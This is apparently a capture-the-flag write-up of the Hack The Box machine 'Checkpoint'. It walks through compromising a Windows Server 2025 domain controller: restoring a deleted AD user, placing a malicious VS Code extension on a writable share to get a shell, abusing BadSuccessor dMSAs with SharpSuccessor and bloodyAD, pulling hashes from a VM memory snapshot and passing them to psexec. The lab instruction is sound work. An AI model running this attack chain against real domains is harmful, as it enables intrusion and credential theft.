---
title: "HTB Checkpoint - Writeup"
date: 2026-12-02
summary: "Active Directory object restoration, VS Code extension abuse, BadSuccessor and credential recovery from a VM memory snapshot."
category: "Hack The Box"
os: "Windows"
difficulty: "Medium"
tags: ["Active Directory", "SMB", "LDAP", "BadSuccessor", "VS Code", "Memory Forensics", "Volatility"]
status: "retired"
draft: false
---

![Checkpoint machine icon](../../images/checkpoint/machine-icon.png)

## Enumeration

Checkpoint started with credentials for a low-privileged domain user, `alex.turner`. The open ports indicated that the target was a domain controller.

| Port | Service |
| --- | --- |
| 53 | DNS |
| 88 | Kerberos |
| 135/593 | RPC |
| 139/445 | SMB |
| 389/636 | LDAP/LDAPS |
| 3268/3269 | Global Catalog LDAP |
| 5985 | WinRM |
| 9389 | AD Web Services |

I started by enumerating SMB shares with the provided credentials.

```bash
smbclient -L //10.129.17.251 -U 'alex.turner%<redacted>'
```

```text
Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
DevDrop         Disk      VS Code extensions share for approved .vsix packages compatible with VS Code engine 1.118.0
IPC$            IPC       Remote IPC
NETLOGON        Disk      Logon server share
SYSVOL          Disk      Logon server share
VMBackups       Disk
<snip>
```

`DevDrop` was unusual. I had read access to the share but no write access. Its description suggested that VS Code extensions placed there were used by some process on the machine. I also noted `VMBackups` for later.

### Domain users and groups

I enumerated domain users using RPC, NetExec and Impacket. The results confirmed the same set of 17 accounts, so I kept the RPC output instead of repeating three versions of the same user list.

```bash
rpcclient -U 'alex.turner%<redacted>' 10.129.17.251 -c "enumdomusers"
nxc ldap 10.129.17.251 -u alex.turner -p '<redacted>' --users
impacket-GetADUsers checkpoint.htb/alex.turner:'<redacted>' -dc-ip 10.129.17.251 -all
```

```text
user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[alex.turner] rid:[0x44d]
user:[ryan.brooks] rid:[0x44f]
user:[svc_deploy] rid:[0x450]
<snip>
user:[lauren.flores] rid:[0x45c]
user:[michael.torres] rid:[0x45d]
user:[kevin.patterson] rid:[0x45e]
user:[brian.jenkins] rid:[0x45f]
user:[megan.perry] rid:[0x460]
user:[max.palmer] rid:[0x13ed]
```

NetExec also identified `DC01`, the `checkpoint.htb` domain, and Windows Server 2025 Build 26100. Some command output in my original notes reports a different instance IP than the command itself; I have kept the recorded addresses rather than treating them as separate hosts.

```bash
nxc ldap 10.129.17.251 -u alex.turner -p '<redacted>' --groups
```

```text
LDAP  10.129.16.159  389  DC01  -Group-  -Members-  -Description-
<snip>
LDAP  10.129.16.159  389  DC01  Hyper-V Administrators                 0  Members of this group have complete and unrestricted access to all features of Hyper-V.
LDAP  10.129.16.159  389  DC01  Access Control Assistance Operators   0  Members of this group can remotely query authorization attributes and permissions for resources on this computer.
LDAP  10.129.16.159  389  DC01  Remote Management Users                1  Members of this group can access WMI resources over management protocols (such as WS-Management via the Windows Remote Management service). This applies only to WMI namespaces that grant access to the user.
<snip>
LDAP  10.129.16.159  389  DC01  VPN-Users                              4
LDAP  10.129.16.159  389  DC01  DevTeam                                3
LDAP  10.129.16.159  389  DC01  DnsAdmins                              0  DNS Administrators Group
LDAP  10.129.16.159  389  DC01  DnsUpdateProxy                         0  DNS clients who are permitted to perform dynamic updates on behalf of some other clients (such as DHCP servers).
LDAP  10.129.16.159  389  DC01  BackupAccess                           1
```

I checked whether any of the enumerated users had Kerberos pre-authentication disabled. This did not reveal an account I could roast directly.

```bash
impacket-GetNPUsers checkpoint.htb/ -usersfile users.txt -no-pass -dc-ip 10.129.17.251
```

```text
[-] User alex.turner doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User ryan.brooks doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User svc_deploy doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User james.harper doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User sarah.mitchell doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User michael.torres doesn't have UF_DONT_REQUIRE_PREAUTH set
```

## Restoring a deleted domain user

Since there was no obvious account to roast, I checked which directory objects `alex.turner` could modify using bloodyAD. Three results stood out.

```bash
bloodyAD -host dc01.checkpoint.htb -d checkpoint.htb -u alex.turner -p '<redacted>' get writable-detail
```

```text
distinguishedName: CN=Deleted Objects,DC=checkpoint,DC=htb
DACL: WRITE

distinguishedName: CN=Mark Davies\0ADEL:2217e877-e2a2-47d7-91d4-99ede36f367e,CN=Deleted Objects,DC=checkpoint,DC=htb

distinguishedName: OU=Employees,DC=checkpoint,DC=htb
## CREATE_CHILD on every objectClass
```

The deleted object was a user named Mark Davies. Objects in the AD Recycle Bin can retain attributes and group memberships while they are in the deleted state. I used the full distinguished name, including the deleted-object GUID, to restore the account. The result confirmed that it was restored to the Employees OU.

```bash
bloodyAD --host dc01.checkpoint.htb -d checkpoint.htb -u alex.turner -p '<redacted>' set restore 'CN=Mark Davies\0ADEL:2217e877-e2a2-47d7-91d4-99ede36f367e,CN=Deleted Objects,DC=checkpoint,DC=htb'
```

```text
[+] CN=Mark Davies\0ADEL:2217e877-e2a2-47d7-91d4-99ede36f367e,CN=Deleted Objects,DC=checkpoint,DC=htb has been restored successfully under CN=Mark Davies,OU=Employees,DC=checkpoint,DC=htb
```

I then queried its `userAccountControl` value.

```bash
nxc ldap 10.129.17.251 -u alex.turner -p '<redacted>' --query "(sAMAccountName=mark.davies)" "userAccountControl"
```

```text
<snip>
LDAP  10.129.16.159  389  DC01  [+] checkpoint.htb\alex.turner:<redacted>
LDAP  10.129.16.159  389  DC01  [+] Response for object: CN=Mark Davies,OU=Employees,DC=checkpoint,DC=htb
LDAP  10.129.16.159  389  DC01  userAccountControl   66048
```

The value `66048` is the combination of `NORMAL_ACCOUNT` (512) and `DONT_EXPIRE_PASSWORD` (65536). The account was already enabled, so there was no need to clear the `ACCOUNTDISABLE` flag.

### Failed AS-REP roasting attempt

Because I could modify Mark's attributes, I tested whether disabling pre-authentication would allow offline password recovery. The first response used Kerberos etype 18, which Hashcat identified as mode 32200.

```bash
bloodyAD --host dc01.checkpoint.htb -d checkpoint.htb -u alex.turner -p '<redacted>' add uac mark.davies -f DONT_REQ_PREAUTH
impacket-GetNPUsers -dc-ip 10.129.16.159 checkpoint.htb/mark.davies -no-pass -format hashcat
hashcat --identify mark.davies.hash
```

```text
The following hash-mode match the structure of your input hash:

    # | Name                              | Category
======+===================================+=================
32200 | Kerberos 5, etype 18, AS-REP       | Network Protocol
```

The wordlist attempt did not recover the password. I then tested a response using etype 23, which Hashcat identified as mode 18200. The second attempt also exhausted the wordlist.

```bash
hashcat -m 32200 mark.davies.hash /usr/share/wordlists/rockyou.txt --force
bloodyAD --host dc01.checkpoint.htb -d checkpoint.htb -u alex.turner -p '<redacted>' set object mark.davies msDS-SupportedEncryptionTypes -v 4
impacket-GetNPUsers -dc-ip 10.129.17.251 checkpoint.htb/mark.davies -no-pass -format hashcat
hashcat -m 18200 mark.davies.hash /usr/share/wordlists/rockyou.txt
```

```text
Approaching final keyspace - workload adjusted.

Session..........: hashcat
Status...........: Exhausted
Hash.Mode........: 18200 (Kerberos 5, etype 23, AS-REP)
Hash.Target......: $krb5asrep$23$mark.davies@CHECKPOINT.HTB:8817axxxxxxxxxxxxxxxxxxxxxxxxxxx...xxxxxx
<snip>
```

John the Ripper did not recover the password either. Instead of spending more time on cracking, I tested the password that had been provided for `alex.turner` against the restored account. It worked.

## Access to DevDrop

I checked the shares again as `mark.davies`.

```bash
nxc smb 10.129.17.251 -u mark.davies -p '<redacted>' --shares
```

```text
<snip>
SMB  10.129.17.251  445  DC01  [*] Enumerated shares
SMB  10.129.17.251  445  DC01  Share     Permissions  Remark
SMB  10.129.17.251  445  DC01  -----     -----------  ------
SMB  10.129.17.251  445  DC01  ADMIN$                 Remote Admin
SMB  10.129.17.251  445  DC01  C$                     Default share
SMB  10.129.17.251  445  DC01  DevDrop   READ,WRITE   VS Code extensions share for approved .vsix packages compatible with VS Code engine 1.118.0
<snip>
```

Unlike Alex, Mark had both read and write permissions on `DevDrop`. This brought me back to the VS Code extension share from the initial enumeration.

## Initial shell through a VS Code extension

A VSIX package is an archive containing the extension's metadata and files. My notes covered two approaches to testing the extension installation process: building the archive manually and using Metasploit's VSIX file-format module.

For the manual approach, I created the following structure:

```text
checkpoint-helper/
â”œâ”€â”€ [Content_Types].xml
â”œâ”€â”€ extension.vsixmanifest
â””â”€â”€ extension/
    â”œâ”€â”€ package.json
    â””â”€â”€ extension.js
```

The manifest identified the extension as `checkpoint-helper`, with an installation target of `Microsoft.VisualStudio.Code`. Its package metadata specified the compatible VS Code engine and the entry point.

```json
{
    "name": "checkpoint-helper",
    "displayName": "Checkpoint Helper",
    "version": "1.0.0",
    "publisher": "trial",
    "engines": { "vscode": "^1.118.0" },
    "activationEvents": ["*"],
    "main": "./extension.js",
    "contributes": {}
}
```

The extension's activation handler was used to demonstrate execution in the context of the account that installed it. The original notes show the payload construction below.

![Extension payload construction from the lab notes](../../images/checkpoint/extension-payload.png)

I packaged the files into the VSIX archive.

```bash
cd ~/checkpoint-helper
zip -r ../checkpoint-helper.vsix '[Content_Types].xml' extension.vsixmanifest extension/
```

```text
  adding: [Content_Types].xml (deflated 42%)
  adding: extension.vsixmanifest (deflated 45%)
  adding: extension/ (stored 0%)
  adding: extension/package.json (deflated 32%)
  adding: extension/extension.js (deflated 53%)
```

After placing the extension on the writable share, I waited for the lab's automated installation process. The listener received a connection.

```bash
smbclient //10.129.17.251/DevDrop -U 'mark.davies%<redacted>' -c 'put checkpoint-helper.vsix'
```

![Incoming connection after the extension was installed](../../images/checkpoint/extension-shell.png)

The second approach in my notes used Metasploit's `multi/fileformat/visual_studio_vsix_exec` module to generate the same type of package, with a matching handler. The resulting VSIX was also uploaded to the share. This was an alternative to building the extension by hand.

## Domain enumeration as ryan.brooks

I was now operating as `ryan.brooks`. I wanted to enumerate the domain using SharpHound, but files transferred to Ryan's user directory were deleted almost immediately. Instead, I placed SharpHound in `C:\Shares\DevDrop` and ran it from there.

```powershell
./SharpHound.exe
```

I imported the collected ZIP into BloodHound and searched for `RYAN.BROOKS@CHECKPOINT.HTB`.

![Ryan's BloodHound object information](../../images/checkpoint/bloodhound-ryan.png)

The Outbound Object Control section revealed `GenericWrite` over `SVC_DEPLOY`.

![GenericWrite relationship between Ryan and the deployment account](../../images/checkpoint/bloodhound-genericwrite.png)

I attempted to change the service account password, but that did not work. GenericWrite does not inherently grant the password-reset extended right, so I needed another route. I also tried obtaining a more stable shell and looked at the Kerberos tickets available in the current session.

```powershell
klist
```

```text
Current LogonId is 0:0x6fa34

Cached Tickets: (1)

#0>     Client: ryan.brooks @ CHECKPOINT.HTB
        Server: krbtgt/CHECKPOINT.HTB @ CHECKPOINT.HTB
        KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96
        Ticket Flags 0x40e10000 -> forwardable renewable initial pre_authent name_canonicalize
        Start Time: 6/14/2026 22:17:48 (local)
        End Time:   6/15/2026 8:17:48 (local)
        Renew Time: 6/21/2026 22:17:48 (local)
        Session Key Type: AES-256-CTS-HMAC-SHA1-96
        Cache Flags: 0x1 -> PRIMARY
        Kdc Called: DC01
```

My first attempt to obtain the ticket using Rubeus failed, so I continued enumerating permissions.

## BadSuccessor

I checked Ryan's permissions over organizational units using PowerView. The output revealed `CreateChild` rights on an OU called `DMSAHolder`.

```powershell
Get-DomainObjectAcl -SearchBase "DC=checkpoint,DC=htb" -ResolveGUIDs | Where-Object { $_.SecurityIdentifier -eq "S-1-5-21-3129162710-3498938529-1807524340-1103" } | Select-Object ObjectDN, ActiveDirectoryRights, ObjectAceType
```

```text
ObjectDN                              ActiveDirectoryRights ObjectAceType
--------                              --------------------- -------------
OU=DMSAHolder,DC=checkpoint,DC=htb     CreateChild
```

I also confirmed the operating system version.

```powershell
Get-DomainController | Select-Object OSVersion
```

```text
OSVersion
---------
Windows Server 2025 Standard
```

This made BadSuccessor worth investigating. Delegated Managed Service Accounts (dMSAs) were introduced with Windows Server 2025. In a vulnerable environment, control over the creation and migration attributes of a dMSA can allow it to inherit the identity-related privileges of a preceding service account.

I used the BadSuccessor permission enumeration script to verify the potential path.

```powershell
. ./badsuccessor.ps1
Get-BadSuccessorOUPermissions
```

```text
Identity                OUs
--------                ---
CHECKPOINT\ryan.brooks  {OU=DMSAHolder,DC=checkpoint,DC=htb}
CHECKPOINT\alex.turner  {OU=Employees,DC=checkpoint,DC=htb}
```

### First attempt with SharpSuccessor

I compiled SharpSuccessor from its source and transferred it to the writable share.

```bash
git clone https://github.com/logangoins/SharpSuccessor
dotnet build SharpSuccessor.csproj -c Release
```

My first attempt targeted `svc_deploy` using the `DMSAHolder` OU. SharpSuccessor reported that it had created the dMSA and updated the relevant attributes.

```powershell
.\SharpSuccessor.exe add /impersonate:svc_deploy /path:"OU=DMSAHolder,DC=checkpoint,DC=htb" /account:ryan.brooks /name:evil_dMSA
```

```text
<snip>
[+] Attempting to write userAccountControl attribute
[+] Created dMSA object 'CN=attacker_dMSA' in 'OU=DMSAHolder,DC=checkpoint,DC=htb'
[+] Successfully weaponized dMSA object
[+] Found target account, attempting to write attributes
[+] CN=attacker_dMSA,OU=DMSAHolder,DC=checkpoint,DC=htb written to svc_deploy object
[+] msDS-SupersededServiceAccountState set to 2
[+] Wrote to target account successfully
```

The output uses `attacker_dMSA` even though my notes recorded a different requested name. I then obtained Ryan's TGT and attempted the ticket-based authentication flow.

```powershell
.\Rubeus.exe tgtdeleg /nowrap
``` The Rubeus output contained long ticket blobs that I have omitted rather than including pages of encoded data.

```text
[*] Authenticator etype: aes256_cts_hmac_sha1
[*] Extracted the service ticket session key from the ticket cache: <redacted>
[+] Successfully decrypted the authenticator
[*] base64(ticket.kirbi):
<snip>
```

Although the dMSA had been created and the ticket operation returned data, my attempt to open a PowerShell remote session did not work. I switched to a Linux-side workflow rather than continuing with the same approach.

### Second attempt using bloodyAD

I obtained a fresh TGT for Ryan and saved it as `ryan.kirbi` on Kali. I converted it to ccache format and set the Kerberos cache environment variable.

```bash
impacket-ticketConverter ryan.kirbi ryan.ccache
export KRB5CCNAME=$(pwd)/ryan.ccache
klist
```

```text
Ticket cache: FILE:/home/kali/ryan.ccache
Default principal: ryan.brooks@CHECKPOINT.HTB

Valid starting           Expires                   Service principal
06/16/2026 17:51:11      06/17/2026 03:51:11       krbtgt/CHECKPOINT.HTB@CHECKPOINT.HTB
        renew until 06/23/2026 17:51:11
```

I used the bloodyAD BadSuccessor module with Ryan's Kerberos cache and targeted `SVC_DEPLOY`. This time the tool returned a dMSA TGT and both current and previous keys.

```bash
bloodyAD --host dc01.checkpoint.htb -d checkpoint.htb -u ryan.brooks -k ccache=/home/kali/ryan.ccache add badSuccessor evil_dmsa -t 'CN=SVC_DEPLOY,OU=SERVICEACCOUNTS,DC=CHECKPOINT,DC=HTB' --ou 'OU=DMSAHolder,DC=checkpoint,DC=htb'
```

```text
Clock skew detected. Adjusting local time by 0:35:55.118873. Retrying operation.
[+] Creating DMSA evil_dmsa$ in OU=DMSAHolder,DC=checkpoint,DC=htb
[+] Impersonating: CN=SVC_DEPLOY,OU=SERVICEACCOUNTS,DC=CHECKPOINT,DC=HTB
Clock skew detected. Adjusting local time by 0:35:55.802582. Retrying operation.
<snip>
Realm        : CHECKPOINT.HTB
Sname        : krbtgt/CHECKPOINT.HTB
UserName     : evil_dmsa$
UserRealm    : checkpoint.htb
<snip>
[+] dMSA TGT stored in ccache file evil_dmsa_Vn.ccache

dMSA current keys found in TGS:
AES256: ebf5dxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
AES128: 5b867xxxxxxxxxxxxxxxxxxxxxxxxxxx
RC4: bcffdxxxxxxxxxxxxxxxxxxxxxxxxxxx

dMSA previous keys found in TGS (including keys of preceding managed accounts):
RC4: e1608xxxxxxxxxxxxxxxxxxxxxxxxxxx
```

The previous RC4 key was the interesting part because it corresponded to the preceding managed account. I corrected the clock skew with `ntpdate`, then used the recovered service-account hash to authenticate to WinRM. The instance IP by this stage was `10.129.20.132`.

```bash
sudo ntpdate dc01.checkpoint.htb
```

```text
2026-06-16 18:29:29.635093 (-0400) +2357.602241 +/- 0.033103 dc01.checkpoint.htb 10.129.20.132 s1 no-leap
CLOCK: time stepped by 2357.602241
```

```bash
evil-winrm-py -i 10.129.20.132 -u 'SVC_DEPLOY' -H e1608xxxxxxxxxxxxxxxxxxxxxxxxxxx
```

```text
[*] Connecting to '10.129.20.132:5985' as 'SVC_DEPLOY'
evil-winrm-py PS C:\Users\svc_deploy\Documents> whoami
checkpoint\svc_deploy
```

## Accessing the VM backups

I checked the privileges and group memberships of `svc_deploy`.

```powershell
whoami /priv
whoami /groups
```

```text
Privilege Name                  Description                       State
=============================== ================================= =======
SeMachineAccountPrivilege       Add workstations to domain        Enabled
SeChangeNotifyPrivilege         Bypass traverse checking          Enabled
SeIncreaseWorkingSetPrivilege   Increase a process working set    Enabled
```

```text
<snip>
BUILTIN\Users                     Alias           S-1-5-32-545
<snip>
NT AUTHORITY\Authenticated Users  Well-known group S-1-5-11
NT AUTHORITY\This Organization    Well-known group S-1-5-15
CHECKPOINT\BackupAccess            Group           S-1-5-21-3129162710-3498938529-1807524340-1123
<snip>
```

The `BackupAccess` group explained why the `VMBackups` share was accessible from this account. I explored it and found a VMware snapshot in the nightly backup directory.

```text
Directory: C:\Shares\VMBackups\NightlyBackup_2024-11-01\memory forensics

Mode   LastWriteTime       Length       Name
----   -------------       ------       ----
-a---- 5/9/2026 7:45 PM     106496000    Windows Server 2019-000001.vmdk
-a---- 5/9/2026 7:40 PM     2147483648   Windows Server 2019-Snapshot1.vmem
-a---- 5/9/2026 7:40 PM     138164859    Windows Server 2019-Snapshot1.vmsn
-a---- 5/9/2026 7:39 PM     270840       Windows Server 2019.nvram
-a---- 5/9/2026 7:45 PM     7642         Windows Server 2019.scoreboard
-a---- 5/9/2026 7:39 PM     10199695360  Windows Server 2019.vmdk
-a---- 5/9/2026 7:39 PM     502          Windows Server 2019.vmsd
-a---- 5/9/2026 7:45 PM     2749         Windows Server 2019.vmx
-a---- 5/9/2026 7:22 PM     274          Windows Server 2019.vmxf
```

The `.vmem` file was a 2 GiB memory snapshot, considerably smaller than the full virtual disk. I downloaded it over SMB instead of WinRM to avoid the overhead of transferring a large file through the remote shell.

```bash
impacket-smbclient 'checkpoint.htb/svc_deploy@10.129.20.132' -hashes ':e1608xxxxxxxxxxxxxxxxxxxxxxxxxxx'
```

```text
# use VMBackups
# cd NightlyBackup_2024-11-01
# cd memory forensics
# get Windows Server 2019-Snapshot1.vmem
```

Since the SMB client did not display a transfer percentage, I monitored the local file size while it downloaded.

```bash
watch -n 2 'du -sh ~/'"'"'Windows Server 2019-Snapshot1.vmem'"'"' 2>/dev/null'
```

![Monitoring the memory snapshot download](../../images/checkpoint/memory-download.png)

## Memory forensics

After the transfer finished, I examined the snapshot with Volatility 3. The version used in my notes was 2.28.1. It warned that `windows.hashdump` had been renamed to `windows.registry.hashdump`.

```bash
vol -f ~/'Windows Server 2019-Snapshot1.vmem' windows.hashdump
```

```text
Volatility 3 Framework 2.28.1
<snip>
User             rid   lmhash                            nthash
Administrator    500   aad3bxxxxxxxxxxxxxxxxxxxxxxxxxxx   f29e9xxxxxxxxxxxxxxxxxxxxxxxxxxx
Guest            501   aad3bxxxxxxxxxxxxxxxxxxxxxxxxxxx   31d6cxxxxxxxxxxxxxxxxxxxxxxxxxxx
DefaultAccount   503   aad3bxxxxxxxxxxxxxxxxxxxxxxxxxxx   31d6cxxxxxxxxxxxxxxxxxxxxxxxxxxx
WDAGUtilityAccount 504 aad3bxxxxxxxxxxxxxxxxxxxxxxxxxxx   28f8dxxxxxxxxxxxxxxxxxxxxxxxxxxx
```

The memory snapshot contained an Administrator NT hash. I tested whether it was still valid on the current domain controller. It was, and Impacket's PsExec opened a SYSTEM shell.

```bash
impacket-psexec 'checkpoint.htb/Administrator@10.129.20.132' -hashes ':f29e9xxxxxxxxxxxxxxxxxxxxxxxxxxx'
```

```text
[*] Requesting shares on 10.129.20.132.....
[*] Found writable share ADMIN$
[*] Uploading file vtOuhUoj.exe
[*] Opening SVCManager on 10.129.20.132.....
[*] Creating service JiKQ on 10.129.20.132.....
[*] Starting service JiKQ.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.26100.32860]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32>
```

## Root flag

The root flag was located on `max.palmer`'s desktop. Even as SYSTEM, the file's permissions initially prevented me from reading it. I confirmed the current identity and adjusted the file's ACL as recorded in my notes.

```text
C:\Users\max.palmer\Desktop> whoami
nt authority\system

C:\Users\max.palmer\Desktop> icacls root.txt /grant "NT AUTHORITY\SYSTEM:F"
processed file: root.txt
Successfully processed 1 files; Failed processing 0 files

C:\Users\max.palmer\Desktop> type root.txt
<redacted>
```

This confirmed SYSTEM access and the final flag.

